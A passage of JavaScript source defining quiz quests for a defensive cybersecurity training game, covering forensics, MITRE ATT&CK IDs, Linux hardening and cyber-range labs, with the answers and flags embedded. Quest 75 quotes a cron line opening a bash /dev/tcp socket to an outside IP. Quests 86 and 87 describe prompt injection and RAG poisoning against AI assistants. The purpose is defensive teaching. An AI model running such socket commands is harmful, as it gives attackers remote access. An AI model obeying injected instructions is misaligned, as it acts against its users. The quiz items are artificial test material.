    'Never trust file extensions! Always inspect magic bytes ("file" or "xxd") during malware upload validation.'),

  makeQuest(59, 'hard', 'DFIR & Logs', 'Disguised Windows PE Magic Bytes',
    'Forensics -> An uploaded archive begins with hex "4D 5A" ("MZ") followed by a PE header. What 2-letter format identifies Windows executables/DLLs?',
    ['pe', 'mz', 'pe32', 'pe64'],
    'Portable Executable (2 letters).', 'hex2txt',
    'Blocking unexpected MZ/PE and ELF magic bytes at upload gateways prevents polyglot payload staging.'),

  makeQuest(60, 'hard', 'DFIR & Logs', 'ZIP / DOCX / JAR Archive Magic',
    'Carving -> A raw packet capture contains embedded bytes starting with "50 4B 03 04" ("PK.."). Name the 3-letter archive format.',
    ['zip', 'pkzip'],
    'Named after Phil Katz (PK) — 3-letter archive format.', 'hex2txt',
    'DOCX, XLSX, APK, and JAR files all use ZIP magic headers; inspect inner manifests before opening untrusted files.'),

  makeQuest(61, 'hard', 'Malware & MITRE', 'MITRE ATT&CK Ransomware Encryption',
    'Threat Intel -> A ransomware syndicate encrypts production Linux volumes for extortion. What MITRE ATT&CK Technique ID covers "Data Encrypted for Impact" (Txxxx)?',
    ['t1486'],
    'Impact tactic ID starting with T148..', 'status',
    'Mapping incidents to MITRE ATT&CK IDs (like T1486) lets SOC teams build reusable Sigma/EDR detection rules.'),

  makeQuest(62, 'hard', 'Malware & MITRE', 'MITRE ATT&CK Phishing Initial Access',
    'Incident Report -> Employee clicked a spoofed invoice attachment leading to workstation compromise. What MITRE ATT&CK Technique ID covers Phishing (Txxxx)?',
    ['t1566'],
    'Initial Access technique ID in the T156x range.', 'status',
    'T1566 (Phishing) remains a top initial access vector — combine DMARC p=reject with FIDO2 hardware MFA.'),

  makeQuest(63, 'hard', 'Malware & MITRE', 'MITRE ATT&CK OS Credential Dumping',
    'EDR Alert -> Suspicious process attempted to read LSASS memory / /etc/shadow hashes. What MITRE ATT&CK Technique ID covers OS Credential Dumping (Txxxx)?',
    ['t1003'],
    'Credential Access ID starting with T100..', 'status',
    'Enable Credential Guard (Windows) and strict ptrace_scope=2 + shadow permissions (Linux) to block T1003.'),

  makeQuest(64, 'hard', 'Malware & MITRE', 'MITRE ATT&CK Process Injection',
    'Memory Forensics -> Malware allocated RWX memory inside a trusted svchost.exe process. What MITRE ATT&CK Technique ID covers Process Injection (Txxxx)?',
    ['t1055'],
    'Defense Evasion / Privilege Escalation ID T105x.', 'status',
    'Monitor unbacked executable memory regions (Volatility malfind) and anomalous cross-process OpenProcess calls.'),

  makeQuest(65, 'hard', 'Malware & MITRE', 'MITRE ATT&CK Command & Scripting',
    'SOC Alert -> Encoded PowerShell / Bash one-liner spawned directly from a web server worker. What MITRE ATT&CK Technique ID covers Command and Scripting Interpreter (Txxxx)?',
    ['t1059'],
    'Execution tactic ID in the T105x range.', 'status',
    'Web workers (www-data/nginx) should almost never spawn interactive shells; alert immediately on T1059 child processes.'),

  makeQuest(66, 'hard', 'Linux & Kernel', 'Firewall Rule Shadowing Audit',
    'Inspect "cat firewall.rules". Rule #1 ALLOWS 0.0.0.0/0 to TCP/22 BEFORE Rule #2 DENIES 203.0.113.0/24. Because iptables evaluates top-down, which rule number shadows the deny?',
    ['1', 'rule 1', 'rule #1'],
    'Check "cat firewall.rules" — first matching rule wins in iptables.', 'cat',
    'Always place specific DENY/DROP rules above broad ALLOW rules, or better yet use a default-DROP policy with narrow allowlists.'),

  makeQuest(67, 'hard', 'Linux & Kernel', 'Kernel Ptrace Restriction Sysctl',
    'Which Linux sysctl parameter (kernel.yama._____) restricts non-root processes from attaching debuggers or dumping memory of sibling user processes?',
    ['ptrace_scope', 'kernel.yama.ptrace_scope'],
    'Starts with ptrace_... under kernel.yama.', 'status',
    'Setting kernel.yama.ptrace_scope = 2 prevents user-space malware from injecting into your running browser or SSH agent.'),

  makeQuest(68, 'hard', 'Linux & Kernel', 'Kernel Pointer Leak Protection',
    'To harden Debian against local kernel exploits, which sysctl key (kernel._____) hides raw kernel memory addresses in /proc/kallsyms from unprivileged users?',
    ['kptr_restrict', 'kernel.kptr_restrict'],
    'Short for Kernel Pointer Restrict (kptr_...).', 'status',
    'Setting kernel.kptr_restrict = 2 deprives local privilege-escalation exploits of KASLR memory layout info.'),

  makeQuest(69, 'hard', 'Linux & Kernel', 'Linux Kernel Audit Subsystem',
    'Which Linux kernel auditing daemon logs every syscall, file modification on /etc/passwd, and execve command for forensic incident timelines?',
    ['auditd', 'linux audit'],
    'Ends with "d" for daemon — pairs with ausearch & aureport.', 'status',
    'Configuring immutable auditd rules on /etc/sudoers, /etc/ssh/sshd_config, and /etc/cron* captures tamper attempts instantly.'),

  makeQuest(70, 'hard', 'SOC & Crypto', 'JWT + XOR Chained Recovery',
    'Inspect "cat auth_jwt.tok" (unlocks at Rank 2+). Decode the JWT with "jwtdec", extract the hex "cipher" claim, and decrypt it with "xor 0x3F <hex>".',
    ['mirage_key', 'fs{mirage_key}'],
    'Chain: cat auth_jwt.tok -> jwtdec <tok> -> xor 0x3F <cipher>', 'jwtdec',
    'Chained JWT + XOR extraction mirrors real-world token & malware configuration reverse engineering.'),

  makeQuest(71, 'hard', 'SOC & Crypto', 'XOR Keystream Recovery (0x55)',
    `Forensic memory slice (XOR key 0x55): "${xorHex('KERNEL_SHIELD', 0x55)}". Decrypt using built-in "xor".`,
    ['kernel_shield'],
    'Run: xor 0x55 <hex bytes>', 'xor',
    'Byte 0x55 (01010101 in binary) is a classic alternating-bit obfuscation mask found in firmware and packers.'),

  makeQuest(72, 'hard', 'AppSec & Containers', 'Dangerous Docker Socket Mount',
    'Container Audit -> A developer mounted "/var/run/_____" inside an untrusted web container, granting instant host root escape. Name the exact socket filename.',
    ['docker.sock', '/var/run/docker.sock'],
    'Ends in .sock inside /var/run/.', 'status',
    'Never mount /var/run/docker.sock into internet-facing containers; anyone inside can spawn a privileged host container.'),

  makeQuest(73, 'hard', 'AppSec & Containers', 'Linux Container Syscall Filter',
    'Which Linux kernel sandboxing mechanism filters allowed system calls per container process using BPF policies (often paired with AppArmor)?',
    ['seccomp', 'seccomp-bpf'],
    'Short for Secure Computing Mode.', 'status',
    'Seccomp blocks risky kernel syscalls (like kexec_load, ptrace, mount) inside containers and web browsers.'),

  makeQuest(74, 'hard', 'Network Forensics', 'CIDR /22 Supernet Host Capacity',
    'Enterprise SOC allocates 10.44.0.0/22 for a corporate office. Use "cidr 10.44.0.0/22" to find the exact broadcast IP of this supernet.',
    ['10.44.3.255'],
    'Run: cidr 10.44.0.0/22', 'cidr',
    'A /22 aggregates four contiguous /24 blocks (.0.0 through .3.255 = 1,022 usable hosts).'),

  makeQuest(75, 'hard', 'DFIR & Logs', 'Suspicious Cron Reverse Listener',
    'Incident Triage -> Root crontab contains: "*/5 * * * * /bin/bash -c \'exec 5<>/dev/tcp/198.51.100.7/4444\'". Which standard Linux virtual path is abused here to open a raw socket?',
    ['/dev/tcp', 'dev/tcp'],
    'Bash built-in pseudo-device path starting with /dev/...', 'status',
    'Bash /dev/tcp requires zero external tools like netcat — restrict egress firewall ports so outbound 4444 drops immediately.'),

  makeQuest(76, 'hard', 'Web & OWASP', 'JavaScript Prototype Pollution Key',
    'Node.js Code Review -> Unsanitized JSON recursive merge allows an attacker to inject properties into every JS object via what special 9-character key?',
    ['__proto__', 'constructor.prototype'],
    'Double underscore + proto + double underscore.', 'status',
    'Guard object merges with Object.create(null) or explicitly reject __proto__, constructor, and prototype keys.'),

  makeQuest(77, 'hard', 'Web & OWASP', 'JWT Asymmetric-to-HMAC Confusion',
    'Critical Auth Bug -> Server expected RS256 (public/private key) but let an attacker sign an HS256 token using the server\'s public key. Name this 2-word vulnerability: Algorithm _____.',
    ['algorithm confusion', 'confusion', 'key confusion'],
    'Algorithm C________.', 'status',
    'Always enforce a single fixed verification algorithm matching your key type; never trust the token header alg blindly.'),

  makeQuest(78, 'hard', 'Cloud & IAM', 'AWS IMDSv2 Defense Mechanism',
    'Why does enforcing AWS IMDSv2 neutralize simple GET-based SSRF metadata theft? Because IMDSv2 requires a session token fetched via which HTTP verb (3 letters)?',
    ['put', 'http put'],
    '3-letter HTTP method required before GETting metadata in IMDSv2.', 'status',
    'Enforcing HttpTokens=required (IMDSv2) stops classic GET SSRF proxies from reading IAM instance role credentials.'),

  makeQuest(79, 'hard', 'DFIR & Logs', 'DNS Exfil Hex Label Decode',
    `DNS resolver captured anomalous query: "${hex('EXFIL')}.01.sync-check.invalid". Decode the hex leftmost label.`,
    ['exfil'],
    'Run: hex2txt <first label>', 'hex2txt',
    'Hex-encoded leftmost DNS labels are a textbook signature of covert data exfiltration tools like dnscat2.'),

  makeQuest(80, 'hard', 'Linux & Kernel', 'Linux Kernel Fine-Grained Privilege',
    'Instead of granting full root SUID to /usr/bin/ping, modern Linux grants only "cap_net_raw" using what 12-letter privilege model (plural: Linux _____)?',
    ['capabilities', 'linux capabilities', 'posix capabilities'],
    'Managed with getcap and setcap.', 'status',
    'Audit binary capabilities via "getcap -r / 2>/dev/null" — overly broad caps like cap_setuid enable instant root escalation.'),

  /* ==================== TIER 4: ELITE (081 - 100) — +500 XP ==================== */
  makeQuest(81, 'elite', 'SOC & Crypto', 'Apex Shard Triple-Cipher Unwrap',
    'Inspect "cat apex_shard.enc" (TElWQUNWS1o=). Chain 3 built-in tools: b64dec -> rev -> atbash to recover the Apex Master Flag.',
    ['apexzero', 'fs{apexzero}'],
    'Chain: b64dec TElWQUNWS1o= -> rev <out> -> atbash <out>', 'b64dec',
    'Layered transformations test disciplined step-by-step analysis — verify every intermediate output cleanly.'),

  makeQuest(82, 'elite', 'SOC & Crypto', 'Triple-Layer Hex + XOR + Caesar',
    `Elite Artifact -> Payload was shifted Caesar +3, XORed with 0x42, and output as hex: "${xorHex(caesar('PHANTOM_OPS', 3), 0x42)}". Recover the original phrase.`,
    ['phantom_ops'],
    'Reverse order: xor 0x42 <hex> -> caesar -3 <text>', 'xor',
    'Always invert multi-layer crypto pipelines in exact LIFO (Last-In, First-Out) reverse order!'),

  makeQuest(83, 'elite', 'SOC & Crypto', 'Triple-Layer Base64 + Atbash + Rev',
    `Intercepted Vault Key -> "${b64(rev(atbash('WHITEHAT_APEX')))}". Unwrap Base64, reverse it, and apply Atbash.`,
    ['whitehat_apex'],
    'Chain: b64dec -> rev -> atbash', 'b64dec',
    'Combining encoding + transposition + substitution mirrors real CTF final bosses and custom packer stages.'),

  makeQuest(84, 'elite', 'AI Security & PQC', 'NIST Post-Quantum KEM Standard',
    'To protect encrypted traffic against "Harvest Now, Decrypt Later" quantum threats, NIST standardized Kyber in FIPS 203 under what hyphenated name (ML-___)?',
    ['ml-kem', 'kyber', 'ml-kem-768', 'fips 203'],
    'Module-Lattice Key Encapsulation Mechanism (ML-___).', 'status',
    'Hybrid X25519MLKEM768 is already live in Chrome, Cloudflare, and OpenSSH — adopt PQC early for long-lived secrets.'),

  makeQuest(85, 'elite', 'AI Security & PQC', 'NIST Post-Quantum Signature Standard',
    'Under FIPS 204, NIST standardized the Dilithium post-quantum digital signature algorithm under what hyphenated name (ML-___)?',
    ['ml-dsa', 'dilithium', 'fips 204'],
    'Module-Lattice Digital Signature Algorithm (ML-___).', 'status',
    'ML-DSA replaces vulnerable RSA/ECDSA code-signing and TLS certificate signatures against future quantum computers.'),

  makeQuest(86, 'elite', 'AI Security & PQC', 'Indirect LLM Prompt Injection Defense',
    'An AI support agent summarizes untrusted web pages containing hidden instructions telling it to call delete_user(). Name this 2-word AI attack (OWASP LLM01).',
    ['prompt injection', 'indirect prompt injection'],
    'OWASP Top 10 for LLM #1: ______ Injection.', 'status',
    'Never grant an LLM autonomous privileged tool calls over untrusted data without strict schema bounds and human approval.'),

  makeQuest(87, 'elite', 'AI Security & PQC', 'RAG Vector Knowledge Poisoning',
    'Attackers plant manipulated documents into an enterprise vector database so an AI assistant outputs malicious code snippets. What 3-letter AI retrieval architecture is being poisoned?',
    ['rag', 'retrieval-augmented generation'],
    'Retrieval-Augmented Generation (3 letters).', 'status',
    'Apply document provenance signing, access-control filtering, and strict output sanitization across RAG pipelines.'),

  makeQuest(88, 'elite', 'Windows & AD', 'Active Directory Kerberoasting Event',
    'Threat Hunting -> An unprivileged domain account requests dozens of RC4-encrypted Service Tickets (TGS) in 5 seconds for offline cracking. Which Windows Security Event ID logs TGS requests?',
    ['4769', 'event 4769', 'event id 4769'],
    'Four-digit Windows Security Event ID in the 476x range.', 'status',
    'Alerting on Event ID 4769 with Ticket Encryption Type 0x17 (RC4) rapidly detects Kerberoasting in Active Directory.'),

  makeQuest(89, 'elite', 'Windows & AD', 'Windows Successful Logon Event ID',
    'DFIR Timeline -> You are correlating lateral movement Logon Type 3 (Network) and Type 10 (RDP) entries in Security.evtx. What 4-digit Event ID marks a successful logon?',
    ['4624', 'event 4624', 'event id 4624'],
    'Paired with 4625 (Failed Logon).', 'status',
    'Correlating Event 4624 Logon Types (2=Interactive, 3=Network, 10=RDP) exposes lateral movement timelines cleanly.'),

  makeQuest(90, 'elite', 'Windows & AD', 'Golden Ticket Forgery Account',
    'If an adversary compromises the password hash of which 6-letter built-in Active Directory account can they forge Kerberos TGT Golden Tickets for the entire domain?',
    ['krbtgt'],
    'Built-in Kerberos Ticket Granting Ticket account (6 letters).', 'status',
    'Recovering from domain compromise requires resetting the krbtgt password TWICE (separated by ticket lifetime).'),

  makeQuest(91, 'elite', 'Network Forensics', 'Internet Route Hijack Defense',
    'To prevent malicious ASN route leaks and BGP prefix hijacking at global internet exchanges, network operators sign ROAs using what 4-letter cryptographic framework?',
    ['rpki', 'route origin validation', 'rov'],
    'Resource Public Key Infrastructure (4 letters).', 'status',
    'Deploying RPKI Route Origin Authorizations (ROAs) + ROV drops unauthorized BGP prefix announcements automatically.'),

  makeQuest(92, 'elite', 'AppSec & Containers', 'Software Bill of Materials Standard',
    'After Log4Shell and XZ Utils supply-chain attacks, governments require a machine-readable inventory of every nested library inside a build. Name this 4-letter acronym.',
    ['sbom', 'software bill of materials'],
    'Short for Software Bill of Materials.', 'status',
    'Generating CycloneDX or SPDX SBOMs in CI lets security teams locate vulnerable transitive dependencies in seconds.'),

  makeQuest(93, 'elite', 'AppSec & Containers', 'Kubernetes Cluster Secret Store',
    'Cloud Audit -> Misconfigured firewall exposed TCP/2379 on a Kubernetes control plane without mTLS, allowing unauthenticated reads of all cluster Secrets. Name this 4-letter datastore.',
    ['etcd'],
    'Distributed key-value store backing Kubernetes (4 letters).', 'status',
    'Always bind etcd to private interfaces, require mutual TLS client certificates, and enable encryption at rest.'),

  makeQuest(94, 'elite', 'AppSec & Containers', 'Supply Chain Dependency Confusion',
    'An attacker registers a public npm/PyPI package with the exact same name as a company\'s internal private package at version 99.0.0 so CI installs it. Name this 2-word attack: Dependency _____.',
    ['dependency confusion', 'confusion', 'namespace confusion'],
    'Dependency C________.', 'status',
    'Use scoped registries (@org/pkg), lockfiles with SHA-512 integrity hashes, and private registry pinning.'),

  makeQuest(95, 'elite', 'Malware & MITRE', 'Malware Pattern Matching Language',
    'Threat researchers write portable binary and string signature rules ("rule Suspicious_ELF { strings: ... condition: ... }") using what 4-letter open-source engine?',
    ['yara'],
    'Created by VirusTotal — 4 letters starting with Y.', 'status',
    'YARA lets blue teams scan disks, RAM dumps, and uploads deterministically for specific malware family artifacts.'),

  makeQuest(96, 'elite', 'Malware & MITRE', 'Generic SIEM Detection Format',
    'While YARA matches files and Snort/Suricata match packets, what 5-letter YAML open standard writes vendor-neutral SIEM log detection rules?',
    ['sigma'],
    'Greek letter (5 letters) — compiles to Splunk, Elastic, Sentinel, QRadar.', 'status',
    'Sigma rules allow SOC analysts to share threat-hunting detections across completely different SIEM platforms.'),

  makeQuest(97, 'elite', 'Linux & Kernel', 'In-Kernel Runtime Security Engine',
    'Modern Linux EDR and cloud-native firewalls (Falco, Cilium, Tetragon) trace syscalls and drop malicious packets inside the kernel safely using what 4-letter technology?',
    ['ebpf', 'bpf'],
    'Extended Berkeley Packet Filter (4 letters).', 'status',
    'eBPF provides near-zero-overhead syscall observability and runtime enforcement without risky kernel modules.'),

  makeQuest(98, 'elite', 'Network Forensics', 'Mutual Certificate Authentication',
    'Zero-Trust service meshes require BOTH the server AND the client to present signed X.509 certificates during the TLS handshake. Name this 4-letter protocol shorthand.',
    ['mtls', 'mutual tls'],
    'm + TLS.', 'status',
    'mTLS prevents rogue machines on an internal network from even establishing a TCP application session with APIs.'),

  makeQuest(99, 'elite', 'Network Forensics', 'CIDR /27 Incident Containment',
    'Critical Containment -> Ransomware beacon originated at 10.99.240.142/27. Use "cidr 10.99.240.142/27" and submit the exact LAST usable host IP in that subnet.',
    ['10.99.240.158'],
    'Run: cidr 10.99.240.142/27 — read "Usable Range" end IP!', 'cidr',
    'Fast, exact subnet isolation stops lateral spread during live ransomware response without taking down adjacent systems.'),

  makeQuest(100, 'elite', 'SOC & Crypto', 'Grandmaster Final — Multi-Stage Boss',
    `FINAL BOSS (CTF-100) -> Combine 4 tools on this live artifact! JWT: "${b64url({ alg: 'EdDSA', tier: 'ELITE' })}.${b64url({ op: 'CTF-100', payload: xorHex(rev(b64('GRANDMASTER_WHITEHAT')), 0x2F) })}.verified". Decode JWT -> xor 0x2F <payload> -> rev -> b64dec!`,
    ['grandmaster_whitehat', 'fs{grandmaster_whitehat}'],
    'Chain: jwtdec <tok> -> xor 0x2F <payload> -> rev <out> -> b64dec <out>', 'jwtdec',
    'Multi-stage cryptographic recovery proves disciplined end-to-end blue-team analytical skill!'),

  /* ==================== +20 DEFENSIVE STRATEGY CHALLENGES (101 - 120) ==================== */
  makeQuest(101, 'easy', 'Account Defense', 'Phishing-Resistant Hardware MFA',
    'Scammers use AiTM phishing proxies to steal 6-digit SMS and app OTP codes. Which 5-character open authentication standard (used by YubiKey & Passkeys) binds login cryptographically to the real domain?',
    ['fido2', 'webauthn', 'passkey', 'u2f'],
    'Starts with FIDO... (or WebAuthn).', 'status',
    'FIDO2 / WebAuthn passkeys verify the exact TLS origin domain in hardware, neutralizing phishing proxies completely.'),

  makeQuest(102, 'easy', 'Database Defense', 'Loopback-Only Database Binding',
    'You deploy PostgreSQL or Redis for a local web server and must prevent external internet scanners from reaching the DB port. Which exact IPv4 loopback address should you bind it to?',
    ['127.0.0.1', 'localhost'],
    'Standard IPv4 loopback address starting with 127.', 'status',
    'Binding databases strictly to 127.0.0.1 or a private WireGuard interface eliminates direct internet DB attacks.'),

  makeQuest(103, 'easy', 'Webserver Defense', 'Disable Nginx Directory Listing',
    'Misconfigured webservers expose raw directory listings of /backups/ or /uploads/. Which 9-letter Nginx directive must be set to "off" to stop directory browsing?',
    ['autoindex', 'autoindex off'],
    'Single word combining auto + index.', 'status',
    'Setting "autoindex off;" and "server_tokens off;" hides file listings and exact version banners from scanners.'),

  makeQuest(104, 'easy', 'Account Defense', 'SIM-Swap Account Hijack Defense',
    'Fraudsters bribe or trick mobile carriers into transferring a victim\'s phone number to a rogue SIM card to intercept text-message login codes. Name this 2-word attack (___ Swap).',
    ['sim swap', 'sim-swap', 'sim swapping', 'sim jacking'],
    'Two words: SIM ____.', 'status',
    'Never use SMS as your primary 2FA on email, banking, or social media — switch to TOTP authenticator apps or FIDO2 hardware keys.'),

  makeQuest(105, 'easy', 'Backup Defense', 'Ransomware-Proof 3-2-1 Backup Rule',
    'In the classic 3-2-1 backup strategy (3 copies, 2 media types, 1 offsite), what crucial 4th property ensures even a compromised admin account cannot delete or encrypt your offsite backup?',
    ['immutable', 'air-gapped', 'offline', 'immutability', 'worm'],
    'Read-only / unchangeable backups (starts with immut... or offline).', 'status',
    'Immutable object-lock or offline air-gapped backups guarantee clean recovery from ransomware without ever paying extortion.'),

  makeQuest(106, 'normal', 'Database Defense', 'PostgreSQL Modern Password Hash',
    'In PostgreSQL pg_hba.conf, legacy "md5" password auth is deprecated. Which modern salted challenge-response method (scram-___-___) should defenders enforce?',
    ['scram-sha-256', 'scram-sha256', 'scram'],
    'SCRAM paired with SHA-256 (hyphenated).', 'status',
    'Enforcing scram-sha-256 plus hostssl in pg_hba.conf protects database credentials in transit and at rest.'),

  makeQuest(107, 'normal', 'Webserver Defense', 'Nginx Request Rate-Limiting Directive',
    'To stop brute-force login floods and Layer-7 scraper abuse at the webserver edge, which Nginx http-block directive defines a shared per-IP rate zone (limit_req_____)?',
    ['limit_req_zone', 'limit_req'],
    'limit_req_ + 4-letter word for area.', 'status',
    'Pairing limit_req_zone with burst/nodelay stops automated credential stuffing before requests ever hit your app or database.'),

  makeQuest(108, 'normal', 'Account Defense', 'Rogue Third-Party Social App Cleanup',
    'Attackers trick creators into approving malicious "Analytics Booster" social media integrations that keep access even after a password change. Which 5-letter authorization protocol tokens must you revoke in Connected Apps?',
    ['oauth', 'oauth2', 'oauth 2.0'],
    'Open Authorization standard (5 letters).', 'status',
    'After any suspected account compromise, change passwords, log out all sessions, AND revoke every suspicious OAuth connected app!'),

  makeQuest(109, 'normal', 'Anti-Scam Defense', 'Business Email Compromise Acronym',
    'Scammers spoof a CEO or vendor email requesting an urgent bank wire change. Name this 3-letter financial cybercrime category (mitigated via out-of-band phone callback verification).',
    ['bec', 'business email compromise'],
    '3-letter acronym: Business Email Compromise.', 'status',
    'Never authorize wire transfers or gift-card purchases from email alone — always verify on a previously known phone number.'),

  makeQuest(110, 'normal', 'Blue Team Tools', 'Open-Source Linux Security Auditor',
    'Which popular 5-letter open-source Linux auditing CLI tool ("sudo <tool> audit system") scans Debian/Ubuntu servers for weak SSH configs, missing firewalls, kernel settings, and gives a hardening score?',
    ['lynis'],
    '5-letter security auditing tool by CISOfy starting with Ly...', 'status',
    'Running "sudo lynis audit system" quarterly gives solo defenders and blue teams an instant prioritized hardening checklist.'),

  makeQuest(111, 'hard', 'Webserver Defense', 'Stop Webshell Execution in Uploads',
    'A classic website compromise lets an attacker upload evil.php into /var/www/uploads/ and visit it to gain RCE. Besides validating magic bytes, what must your webserver block inside /uploads/? (Two words: script _____ or PHP execution).',
    ['script execution', 'php execution', 'code execution', 'execution'],
    'Never allow the webserver to execute uploaded files (______ execution).', 'status',
    'Store user uploads outside webroot or serve /uploads/ strictly as static downloads with execution disabled and random filenames.'),

  makeQuest(112, 'hard', 'Database Defense', 'Redis Authentication Directive',
    'Unauthenticated Redis instances exposed on TCP/6379 are hijacked within minutes by cryptominers and SSH-key writers. Which 11-letter redis.conf directive enforces password authentication (and pairs with ACLs)?',
    ['requirepass', 'acl'],
    'Combines require + pass.', 'status',
    'Always bind Redis to 127.0.0.1, enable ACL/requirepass, and rename or disable dangerous commands like FLUSHALL and CONFIG.'),

  makeQuest(113, 'hard', 'Account Defense', 'Infostealer Session Hijack Response',
    'A creator ran a trojanized "sponsor PDF/EXE" that stole browser cookies, bypassing 2FA on YouTube/X/Facebook. Changing the password alone sometimes fails — what active browser artifacts must be revoked immediately?',
    ['sessions', 'session cookies', 'cookies', 'tokens', 'active sessions'],
    'Sign out all active ________ / revoke stolen ________.', 'status',
    'Infostealers hijack live session cookies; immediately clean/reinstall the infected OS, then use "Sign out of all devices" + rotate passwords from a clean device!'),

  makeQuest(114, 'hard', 'Blue Team Tools', 'Open-Source SIEM & Host EDR Platform',
    'Which 5-letter open-source XDR/SIEM platform (agent + manager + dashboard) provides free real-time File Integrity Monitoring (FIM), vulnerability detection, and log alerting for blue teams?',
    ['wazuh'],
    '5-letter open-source SIEM/FIM tool starting with W.', 'status',
    'Wazuh deploys lightweight agents across Linux and Windows hosts so even small companies get enterprise-grade FIM and intrusion alerting for free.'),

  makeQuest(115, 'hard', 'Blue Team Tools', 'High-Speed Network IDS/IPS Engine',
    'Which 8-letter multi-threaded open-source Network IDS/IPS engine inspects live PCAP/interface traffic against Emerging Threats rules to alert or drop malicious payloads in real time?',
    ['suricata', 'snort'],
    '8-letter IDS named after the meerkat species.', 'status',
    'Pairing Suricata network inspection with host-level auditd/Wazuh gives defenders full visibility from wire to syscall.'),

  makeQuest(116, 'elite', 'Database Defense', 'Defense-in-Depth Data-at-Rest Protection',
    'If an attacker steals a raw cloud volume snapshot or physical backup drive, what 3-letter database/storage encryption capability (Transparent Data Encryption) keeps raw disk pages unreadable without the separate KMS key?',
    ['tde', 'kms', 'transparent data encryption', 'luks'],
    '3-letter acronym: Transparent Data Encryption (or LUKS/KMS).', 'status',
    'Always separate encryption keys (managed via KMS/HSM) from encrypted database backups so stolen storage files remain mathematically useless.'),

  makeQuest(117, 'elite', 'Webserver Defense', 'Authenticated Origin Pulls Defense',
    'Attackers discover your real origin server IP via historical DNS records and send DDoS/WAF-bypass traffic directly to your VPS, skipping Cloudflare. Which Cloudflare TLS feature makes your origin reject any request not signed by Cloudflare\'s client certificate?',
    ['authenticated origin pulls', 'origin pulls', 'mtls', 'aop'],
    'Authenticated ______ Pulls (or mTLS).', 'status',
    'Combine Authenticated Origin Pulls + firewalling TCP/443 strictly to Cloudflare IP ranges so origin-bypass attacks hit a brick wall.'),

  makeQuest(118, 'elite', 'Architecture Defense', 'Eliminating Standing Admin Privileges',
    'Instead of leaving root or Cloud Admin roles assigned 24/7 (where one stolen laptop compromises everything), mature security teams grant temporary elevated roles only during approved windows. Name this 3-letter model (___ Access).',
    ['jit', 'just-in-time', 'just in time', 'zsp'],
    'Just-In-Time (3 letters).', 'status',
    'Just-In-Time (JIT) elevation shrinks the window of administrative exposure from 365 days/year down to minutes.'),

  makeQuest(119, 'elite', 'Future Tech Defense', 'Memory-Safe Systems Programming Language',
    'CISA and NSA urge teams building new security-critical parsers, proxies, and system tools to eliminate buffer overflows and use-after-free bugs at compile time using which 4-letter memory-safe language?',
    ['rust'],
    '4-letter systems language famous for its borrow checker.', 'status',
    'Memory-safety vulnerabilities cause ~70% of historical high-severity CVEs — adopting Rust and WebAssembly sandboxes kills entire bug classes by design.'),

  makeQuest(120, 'elite', 'Blue Team Ops', 'Incident Response 6-Phase Standard',
    'In NIST SP 800-61 incident response (Preparation -> Detection & Analysis -> Containment, Eradication & Recovery -> Post-Incident Activity), which critical phase stops active bleeding BEFORE you wipe/eradicate or recover systems?',
    ['containment'],
    '11-letter phase isolating affected hosts before eradication.', 'status',
    'Immediate containment preserves forensic evidence while halting lateral movement before clean eradication and recovery.'),

  /* ==================== BIG ARENA EXPANSION: ORIGINAL VIRTUAL CYBER-RANGE BOXES (121 - 135) ==================== */
  makeQuest(121, 'easy', 'Cyber Range // lab-vault-01', 'Box #1 Stage 1: Service & Path Enumeration',
    'Cyber-Range Target [lab-vault-01.fs.local]: Run "scan lab-vault-01" to enumerate open services and uncover the hidden backup directory accidentally listed in robots.txt. Submit the disallowed backup filename.',
    ['lab_vault_env.bak', '/backup/lab_vault_env.bak'],
    'Run: scan lab-vault-01 — check the robots.txt disallow entry.', 'scan',
    'Never list sensitive backup paths in robots.txt; attackers read robots.txt first during passive reconnaissance.'),

  makeQuest(122, 'easy', 'Cyber Range // lab-vault-01', 'Box #1 Stage 2: Leaked Backup Artifact Extraction',
    `Cyber-Range Target [lab-vault-01.fs.local]: Inspect the exposed backup file using "cat lab_vault_env.bak" and decode the Base64 token "${b64('FS{VAULT_FOOTHOLD_01}')}" to capture the user flag.`,
    ['fs{vault_foothold_01}', 'vault_foothold_01'],
    'Run: cat lab_vault_env.bak -> b64dec <token>', 'b64dec',
    'Backup files (.bak, .old, .swp) left inside webroots bypass server-side execution and download raw secrets as plain text.'),

  makeQuest(123, 'easy', 'Cyber Range // lab-vault-01', 'Box #1 Stage 3: Secret File Permission Remediation',
    'Cyber-Range Target [lab-vault-01.fs.local]: Remediation Audit — Before sealing this box, what strict 3-digit Linux chmod mode locks an application .env file so ONLY the service owner can read it (r--------)?',
    ['400', '0400'],
    'Test with built-in tool: chmod 400 (read-only for owner).', 'chmod',
    'Moving secrets outside the webroot and enforcing chmod 400/600 prevents accidental disclosure and non-owner reads.'),

  makeQuest(124, 'normal', 'Cyber Range // lab-api-02', 'Box #2 Stage 1: Exposed API Schema Recon',
    'Cyber-Range Target [lab-api-02.fs.local]: Run "scan lab-api-02" and inspect "cat lab_api_swagger.json". Which unauthenticated internal endpoint exposes billing invoice records?',
    ['/api/v1/internal/invoices', 'api/v1/internal/invoices'],
    'Run: scan lab-api-02 -> cat lab_api_swagger.json', 'scan',
    'Disable public Swagger/OpenAPI docs in production or put them behind authenticated internal VPN access.'),

  makeQuest(125, 'normal', 'Cyber Range // lab-api-02', 'Box #2 Stage 2: BOLA / IDOR Trace Analysis',
    `Cyber-Range Target [lab-api-02.fs.local]: Inspect "cat lab_api_trace.http" — a user with ID 1042 queried invoice #1001 and received hex-tagged response "${hex('FS{API_BOLA_PATCHED}')}". Decode the hex flag.`,
    ['fs{api_bola_patched}', 'api_bola_patched'],
    'Run: cat lab_api_trace.http -> hex2txt <hex>', 'hex2txt',
    'Broken Object Level Authorization (OWASP API1) is stopped by enforcing server-side ownership checks (WHERE id=? AND owner_id=session.uid).'),

  makeQuest(126, 'normal', 'Cyber Range // lab-api-02', 'Box #2 Stage 3: JWT Audience Claim Pinning',
    'Cyber-Range Target [lab-api-02.fs.local]: Remediation — Which standard 3-letter JWT claim must an API microservice verify alongside signature & exp so tokens issued for a different app cannot be replayed against billing?',
    ['aud', 'audience'],
    '3-letter RFC 7519 claim standing for Audience.', 'jwtdec',
    'Always validate iss, aud, exp, and pinned algorithms (RS256/EdDSA) to prevent cross-service JWT token confusion.'),

  makeQuest(127, 'normal', 'Cyber Range // lab-cloud-03', 'Box #3 Stage 1: Cloud IAM Over-Permission Audit',
    'Cyber-Range Target [lab-cloud-03.fs.local]: Run "scan lab-cloud-03" and inspect "cat lab_cloud_iam.json". Which overly permissive wildcard action + resource pattern grants full bucket exfiltration risk?',
    ['s3:*', 's3:getobject', '*'],
